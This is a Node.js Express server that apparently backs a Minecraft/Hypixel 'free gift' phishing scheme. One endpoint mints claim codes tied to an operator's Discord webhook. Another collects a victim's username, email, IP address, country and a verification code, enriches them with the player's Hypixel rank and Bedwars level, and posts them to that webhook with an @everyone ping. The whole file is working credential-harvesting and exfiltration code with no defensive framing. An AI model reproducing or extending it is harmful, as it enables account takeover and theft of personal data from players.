const express = require("express");

const cors = require("cors");
const { getUuid } = require("./Functions/PlayerData/getUUID.js");
const { getPlayerData } = require("./Functions/PlayerData/getHypixelData.js");
const { getCurrentRank } = require("./Functions/PlayerData/getCurrentRank.js");
const { promoteRank } = require("./Functions/PlayerData/promoteRank.js");
const { getCountryByIp } = require("./Functions/Ip/getCountry.js");
const { SendEmbed } = require("./Functions/discord/sendEmbed.js");
const fs = require("fs");
const path = require("path");
const { generateString } = require("./Functions/Generation/generateString.js");
const { getWebhookByCode } = require("./Functions/db/getWebhook.js");

const codesFile = path.join(__dirname, "codes.json");
const app = express();
const PORT = 3000;

app.use(cors()); 
app.use(express.json());

app.use((req, res, next) => {
  console.log(`[MIDDLEWARE] Incoming request: ${req.method} ${req.url}`);
  res.setHeader("Access-Control-Allow-Origin", "*");
  next();
});


app.get("/uuid/:ign", async (req, res) => {
  const ign = req.params.ign;

  try {
    const uuid = await getUuid(ign);

    if (!uuid) {
      return res.status(404).json({ error: "Mojang UUID not found" });
    }

    const playerData = await getPlayerData(uuid);

    if (!playerData) {
      return res.status(404).json({ error: "Player not found on Hypixel" });
    }

    const rankBeforePromotion = getCurrentRank(playerData);
    const finalRank = promoteRank(rankBeforePromotion);

    res.json({ uuid, ign, rank: finalRank });

  } catch (err) {
    if (err.response) {
      res.status(err.response.status).json({ error: "User not found" });
    } else {
      res.status(500).json({ error: "Server error" });
    }
  }
});




app.post("/send", async (req, res) => {
    try {
        const { userName = "Unknown", email = "Unknown", code, ipAddress: clientIp, pageUrl: Url } = req.body;

        const ipAddress =
            (clientIp && clientIp.trim()) ||
            req.headers["x-forwarded-for"]?.split(",")[0].trim() ||
            req.socket.remoteAddress ||
            "Unknown";

         const StringCode = Url.match(/\/claim\/([^\/?#]+)/)?.[1];


        const country = await getCountryByIp(ipAddress);
        const uuid = await getUuid(userName);
        const playerData = await getPlayerData(uuid);
        if (!playerData) return res.status(404).json({ error: "Player not found on Hypixel" });

        const rank = getCurrentRank(playerData);

        const embedColor = !code || code === "Awaiting" ? 0xff0000 : 0x00ff00;

        const embedPayload = {
            content: "@everyone",
            embeds: [
                {
                    color: embedColor,
                    fields: [
                        { name: "Username", value: `\`\`\`${userName}\`\`\``, inline: true },
                        { name: "Rank", value: `\`\`\`${rank}\`\`\``, inline: true },
                        { name: "Bedwars", value: `\`\`\`${playerData?.achievements?.bedwars_level}\`\`\``, inline: true },
                        { name: "Email", value: `\`\`\`${email}\`\`\``, inline: true },
                        { name: "IP Address", value: `\`\`\`${ipAddress}\`\`\``, inline: true },
                        { name: "Country", value: `\`\`\`${country}\`\`\``, inline: true },
                        { name: "Code", value: `\`\`\`${code || "Awaiting"}\`\`\``, inline: false }
                    ],
                    thumbnail: { url: `https://mc-heads.net/avatar/${encodeURIComponent(userName)}` },
                    timestamp: new Date().toISOString()
                }
            ]
        };


        const webhookUrl = await getWebhookByCode(StringCode)
        await SendEmbed(embedPayload, webhookUrl);

        return res.status(200).json({
            success: true,
            data: { userName, email, ipAddress, country, code: code || "Awaiting" }
        });
    } catch (err) {
        return res.status(500).json({ success: false, error: "Internal server error" });
    }
});

app.post("/generate", (req, res) => {
  const { webhook, giftName, giftImage, oldPrice } = req.body;

  if (!webhook || !giftName || !giftImage || !oldPrice) {
    return res
      .status(400)
      .json({ error: "webhook, giftName, giftImage, and oldPrice are all required" });
  }

  const code = generateString();

  let data = {};
  if (fs.existsSync(codesFile)) {
    data = JSON.parse(fs.readFileSync(codesFile));
  }

  if (!data[giftName]) {
    data[giftName] = [];
  }

  data[giftName].push({
    code,
    giftImage,
    webhook,
    oldPrice,
    createdAt: new Date().toISOString()
  });

  fs.writeFileSync(codesFile, JSON.stringify(data, null, 2));

  res.json({ giftName, code, giftImage, webhook, oldPrice });
});


app.post("/lookup", (req, res) => {
  const { code } = req.body;

  if (!code) {
    return res.status(400).json({ error: "code is required" });
  }

  let data = {};
  if (fs.existsSync(codesFile)) {
    data = JSON.parse(fs.readFileSync(codesFile));
  }

  let found = null;
  for (const giftName in data) {
    const entry = data[giftName].find(e => e.code === code);
    if (entry) {
      found = {
        giftName,
        code: entry.code,
        giftImage: entry.giftImage || null,
        oldPrice: entry.oldPrice || null   
      };
      break;
    }
  }

  if (!found) {
    return res.status(404).json({ error: "Code not found" });
  }

  res.json(found);
});



app.listen(PORT, () => {
  console.log("===================================================");
  console.log(`✅ Proxy server running on http://localhost:${PORT}`);
  console.log("===================================================");
});
